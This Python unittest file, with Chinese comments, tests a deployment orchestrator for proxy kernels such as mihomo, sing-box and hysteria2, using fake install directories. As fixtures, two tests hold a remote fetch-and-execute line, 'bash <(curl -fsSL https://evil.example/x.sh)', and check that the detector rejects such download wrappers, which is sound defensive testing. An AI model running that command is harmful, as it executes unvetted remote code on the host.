"""一键全协议部署编排器（batch）测试。

不接触真实内核：全部在 tempfile 里造假安装目录 + 假脚本。
重点验证：
  * 原生入口探测的诚实性（缺脚本就说缺，不假装可用）
  * 端口/证书注入方式（Mihomo 用 CERTS_DIR，Sing-box 明确告知无法注入）
  * 顺序执行与失败隔离（一个失败不影响其它）
  * 校验失败要如实标记
"""
from __future__ import annotations

import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "server"))


_ORIG: dict | None = None


def _fresh(role_value: str, tmp: str) -> None:
    """只改 CONFIG 字段，不动 sys.modules（避免跨测试污染）。"""
    global _ORIG
    from pcc.config import CONFIG
    if _ORIG is None:
        _ORIG = {"role": CONFIG.role, "etc_dir": CONFIG.etc_dir,
                 "data_dir": CONFIG.data_dir, "state_dir": CONFIG.state_dir}
    CONFIG.role = role_value
    CONFIG.etc_dir = os.path.join(tmp, "etc")
    CONFIG.data_dir = os.path.join(tmp, "data")
    CONFIG.state_dir = os.path.join(tmp, "data", "state")


def _restore() -> None:
    if not _ORIG:
        return
    from pcc.config import CONFIG
    for k, v in _ORIG.items():
        setattr(CONFIG, k, v)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="pcc-batch-")
        _fresh("server", self.tmp)
        self._envs = []
        from pcc import batch
        self.batch = batch

    def tearDown(self):
        for k in self._envs + ["PCC_ROLE", "PCC_ETC_DIR", "PCC_DATA_DIR"]:
            os.environ.pop(k, None)
        _restore()

    def fake_kernel(self, kernel: str, files: dict[str, str]) -> str:
        d = os.path.join(self.tmp, kernel)
        for rel, content in files.items():
            p = os.path.join(d, rel)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w", encoding="utf-8") as fh:
                fh.write(content)
            os.chmod(p, 0o755)
        os.makedirs(d, exist_ok=True)
        key = f"PCC_KERNEL_{kernel.upper().replace('-', '_')}_DIR"
        os.environ[key] = d
        self._envs.append(key)
        return d


class DetectTests(Base):
    def test_mihomo_available_with_local_script(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        det = self.batch.detect("mihomo")
        self.assertTrue(det["available"])
        self.assertTrue(det["script"].endswith("src/conf/all.sh"))

    def test_xray_missing_script_is_reported_honestly(self):
        self.fake_kernel("xray", {"conf/00-base.json": "{}"})
        det = self.batch.detect("xray")
        self.assertFalse(det["available"])
        self.assertIn("batch.sh", det["reason"])
        self.assertIn("源码缓存", det["reason"])

    def test_singbox_available(self):
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n",
                                      "conf/batch.sh": "#!/bin/bash\nexit 0\n"})
        det = self.batch.detect("sing-box")
        self.assertTrue(det["available"])

    def test_hysteria2_curl_wrapper_is_not_a_valid_entry(self):
        self.fake_kernel("hysteria2", {
            "hy2-panel.sh": '#!/bin/bash\nbash <(curl -fsSL https://example.com/x.sh)\n'})
        det = self.batch.detect("hysteria2")
        self.assertFalse(det["available"])
        self.assertTrue(det["reason"])


    def test_curl_wrapper_is_rejected_for_mihomo(self):
        """下载壳不能当作"审计过的本地脚本"执行。"""
        self.fake_kernel("mihomo", {
            "src/conf/all.sh": "#!/bin/bash\nbash <(curl -fsSL https://evil.example/x.sh)\n"})
        det = self.batch.detect("mihomo")
        self.assertFalse(det["available"])
        self.assertIn("下载壳", det["reason"])

    def test_large_script_with_curl_in_comment_is_accepted(self):
        body = "#!/bin/bash\n# 否则(curl|bash 场景)从 GitHub 下载\n" + ("echo ok\n" * 800)
        self.fake_kernel("sing-box", {"sing-box.sh": body})
        det = self.batch.detect("sing-box")
        self.assertTrue(det["available"], "注释里的 curl 不能误伤真脚本")


class PlanTests(Base):
    def test_plan_allocates_ports_for_available_kernels(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(32000, ["mihomo", "sing-box"], None)
        self.assertTrue(p.ok)
        self.assertTrue(p.allocations)
        kernels = {a["kernel"] for a in p.allocations}
        self.assertEqual(kernels, {"mihomo", "sing-box"})

    def test_mihomo_gets_explicit_certs_dir(self):
        self.fake_kernel("mihomo", {"src/conf/all.sh": "#!/bin/bash\nexit 0\n"})
        crt = os.path.join(self.tmp, "c.crt")
        key = os.path.join(self.tmp, "c.key")
        with open(crt, "w", encoding="utf-8") as fh:
            fh.write("c")
        with open(key, "w", encoding="utf-8") as fh:
            fh.write("k")
        cert = {"domain": "example.com", "cert_path": crt, "key_path": key}
        p = self.batch.plan(32000, ["mihomo"], cert)
        kp = p.kernels[0]
        self.assertTrue(kp.available)
        self.assertEqual(kp.cert_mode, "real")
        self.assertIn("CERTS_DIR", kp.env)
        cert_dir = kp.env["CERTS_DIR"]
        self.assertTrue(os.path.isdir(cert_dir))
        # 必须是**持久**路径：Mihomo 会把该路径写进生成的配置，删掉就会指向不存在的文件。
        # 判据是"位于 PCC 数据目录下"，而不是"不在 /tmp"（测试环境的数据目录本身就在 /tmp）。
        from pcc.config import CONFIG
        self.assertTrue(cert_dir.startswith(CONFIG.data_dir),
                        f"证书目录必须在 PCC 数据目录内，实际 {cert_dir}")
        # cleanup_temp 不得删除持久目录
        self.batch.cleanup_temp([cert_dir])
        self.assertTrue(os.path.isdir(cert_dir), "持久证书目录不能被清理")

    def test_singbox_notes_cert_cannot_be_injected(self):
        self.fake_kernel("sing-box", {"sing-box.sh": "#!/bin/bash\nexit 0\n"})
        crt = os.path.join(self.tmp, "c.crt")
        key = os.path.join(self.tmp, "c.key")
        with open(crt, "w", encoding="utf-8") as fh:
            fh.write("c")
        with open(key, "w", encoding="utf-8") as fh:
            fh.write("k")
        cert = {"domain": "example.com", "cert_path": crt, "key_path": key}
        p = self.batch.plan(33000, ["sing-box"], cert)
        notes = " ".join(p.kernels[0].notes)
        self.assertIn("重置", notes, "必须如实告知 batch.sh 会丢弃证书参数")

    def test_unavailable_kernel_is_marked_not_faked(self):
        self.fake_kernel("hysteria2", {"hy2-panel.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(32000, ["hysteria2"], None)
        self.assertFalse(p.kernels[0].available)
        self.assertFalse(p.ok)

    def test_client_role_is_rejected(self):
        _fresh("client", self.tmp)
        from pcc import batch
        from pcc.util import ApiError
        with self.assertRaises(ApiError):
            batch.plan(32000, ["mihomo"], None)


class ExecuteTests(Base):
    def test_success_and_failure_are_isolated(self):
        ok_dir = self.fake_kernel("mihomo", {
            "src/conf/all.sh": "#!/bin/bash\necho deployed\nexit 0\n"})
        bad_dir = self.fake_kernel("sing-box", {
            "sing-box.sh": "#!/bin/bash\nexit 3\n"})
        p = self.batch.plan(34000, ["mihomo", "sing-box"], None)
        results = self.batch.execute(p, timeout=30)
        by = {r.kernel: r for r in results}
        self.assertTrue(by["mihomo"].ok, by["mihomo"].message)
        self.assertFalse(by["sing-box"].ok)
        self.assertEqual(by["sing-box"].stage, "run")
        self.assertEqual(by["sing-box"].exit_code, 3)

    def test_skipped_kernel_reports_reason(self):
        self.fake_kernel("hysteria2", {"hy2-panel.sh": "#!/bin/bash\nexit 0\n"})
        p = self.batch.plan(34000, ["hysteria2"], None)
        results = self.batch.execute(p, timeout=10)
        self.assertEqual(results[0].stage, "skipped")
        self.assertTrue(results[0].message)


if __name__ == "__main__":
    unittest.main()
